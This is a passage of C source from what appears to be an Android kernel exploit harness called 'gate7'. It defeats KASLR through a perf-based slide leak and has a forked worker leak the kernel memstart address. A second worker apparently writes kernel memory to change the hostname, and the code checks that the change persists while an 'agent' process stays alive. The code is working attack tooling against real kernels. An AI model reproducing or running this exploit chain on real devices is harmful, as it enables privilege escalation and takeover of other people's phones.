  g7_write_msg(report_fd, &m);
  close(report_fd);
  y75_g7_trace("w2: lingering\n");
  for (;;) pause();
}

int gate7_retention_run(void) {
  int hold = 30;
  const char *hs = getenv("G7_HOLD_SEC");
  if (hs && atoi(hs) > 0) hold = atoi(hs);

  g7_trace_fd = open("/data/local/tmp/y75_g7_trace.log",
                     O_WRONLY | O_CREAT | O_TRUNC | O_APPEND, 0644);
  {
    static const char *logs[] = {
      "/data/local/tmp/y75_g7_w1.log",
      "/data/local/tmp/y75_g7_w2.log",
      "/data/local/tmp/y75_g7_ra.log",
    };
    for (size_t li = 0; li < 3; li++) {
      int lf = open(logs[li], O_WRONLY | O_CREAT | O_TRUNC, 0644);
      if (lf >= 0) close(lf);
    }
  }
  y75_g7_trace("parent: start pid=%d hold=%d\n", (int)getpid(), hold);

  uint64_t sl = 0;
  if (y75_perf_slide(&sl) != 0) { pr_error("gate7: perf slide failed\n"); return 1; }
  kaslr_done = 1;
  kaslr_base = KIMAGE_TEXT_BASE + sl;
  kaslr_slide = sl;
  rootloop_slide = (uintptr_t)sl;
  pr_success("gate7: slide=%016llx text_base=%016llx hold=%ds\n",
             (unsigned long long)sl, (unsigned long long)kaslr_base, hold);
  y75_g7_trace("parent: slide=%016llx\n", (unsigned long long)sl);

  int p1[2];
  if (pipe(p1) != 0) { pr_error("gate7: pipe1 failed errno=%d\n", errno); return 1; }
  pid_t w1 = fork();
  if (w1 == 0) {
    close(p1[0]);
    g7_memstart_worker(p1[1]);
    _exit(1);
  }
  close(p1[1]);
  y75_g7_trace("parent: forked w1=%d\n", (int)w1);
  struct g7_msg m1;
  memset(&m1, 0, sizeof(m1));
  int r1 = g7_read_msg(p1[0], &m1, 300000);
  y75_g7_trace("parent: w1 result read=%d tag=%u ok=%u value=%016llx\n",
               r1, m1.tag, m1.ok, (unsigned long long)m1.value);
  close(p1[0]);
  if (r1 != 0 || m1.tag != 'M' || !m1.ok) {
    pr_error("gate7: worker1 failed (read=%d tag=%u ok=%u value=%016llx)\n",
             r1, m1.tag, m1.ok, (unsigned long long)m1.value);
    pr_error("GATE7: FAIL (memstart leak worker failed)\n");
    return 1;
  }
  pr_success("gate7: worker1 memstart=%016llx\n", (unsigned long long)m1.value);
  y75_set_memstart_addr(m1.value);
  if (!y75_memstart_known()) {
    pr_error("GATE7: FAIL (invalid memstart %016llx)\n",
             (unsigned long long)m1.value);
    return 1;
  }
  y75_g7_trace("parent: memstart accepted\n");

  int p2[2];
  if (pipe(p2) != 0) { pr_error("gate7: pipe2 failed errno=%d\n", errno); return 1; }
  pid_t w2 = fork();
  if (w2 == 0) {
    close(p2[0]);
    g7_write_worker(p2[1]);
    _exit(1);
  }
  close(p2[1]);
  y75_g7_trace("parent: forked w2=%d\n", (int)w2);
  struct g7_msg m2;
  memset(&m2, 0, sizeof(m2));
  long long tmo_ll = ((long long)hold + 600) * 1000;
  if (tmo_ll > 1800000) tmo_ll = 1800000;
  int tmo = (int)tmo_ll;
  int r2 = g7_read_msg(p2[0], &m2, tmo);
  y75_g7_trace("parent: w2 result read=%d tag=%u ok=%u alive=%u host_ok=%u pid=%d status=%08llx\n",
               r2, m2.tag, m2.ok, m2.alive, m2.host_ok, (int)m2.agent_pid,
               (unsigned long long)m2.value);
  close(p2[0]);
  const char *stage = g7_stage_name();
  int stage_real = (strcmp(stage, "real") == 0);
  char got[128] = {0};
  g7_uname_nodename(got, sizeof(got));
  int parent_host_ok = (strcmp(got, G7_HOSTNAME) == 0);
  y75_g7_trace("parent: uname='%s' host_ok=%d stage=%s\n", got, parent_host_ok, stage);
  if (r2 != 0) {
    pr_error("gate7: worker2 no verdict (read=%d)\n", r2);
    pr_error("GATE7: FAIL (worker2 timeout/failed)\n");
    return 1;
  }
  int ok;
  if (stage_real)
    ok = (m2.tag == 'V' && m2.ok && m2.alive && m2.host_ok && parent_host_ok);
  else
    ok = (m2.tag == 'V' && m2.alive && m2.host_ok);  /* diagnostics: landing + liveness */
  pr_success("gate7: worker2 verdict ok=%u alive=%u host_ok=%u agent_pid=%d parent_uname='%s' stage=%s\n",
             m2.ok, m2.alive, m2.host_ok, m2.agent_pid, got, stage);
  if (stage_real && ok) pr_success("GATE7: PASS (hostname retained %ds and agent alive)\n", hold);
  else if (!stage_real)
    pr_success("GATE7-STAGE[%s]: %s (alive=%u host_ok=%u)\n", stage,
               ok ? "OK" : "FAIL", m2.alive, m2.host_ok);
  else pr_error("GATE7: FAIL (ok=%u alive=%u host_ok=%u parent_host_ok=%d)\n",
                m2.ok, m2.alive, m2.host_ok, parent_host_ok);
  y75_g7_trace("parent: verdict ok=%d\n", ok);
  return ok ? 0 : 1;
}
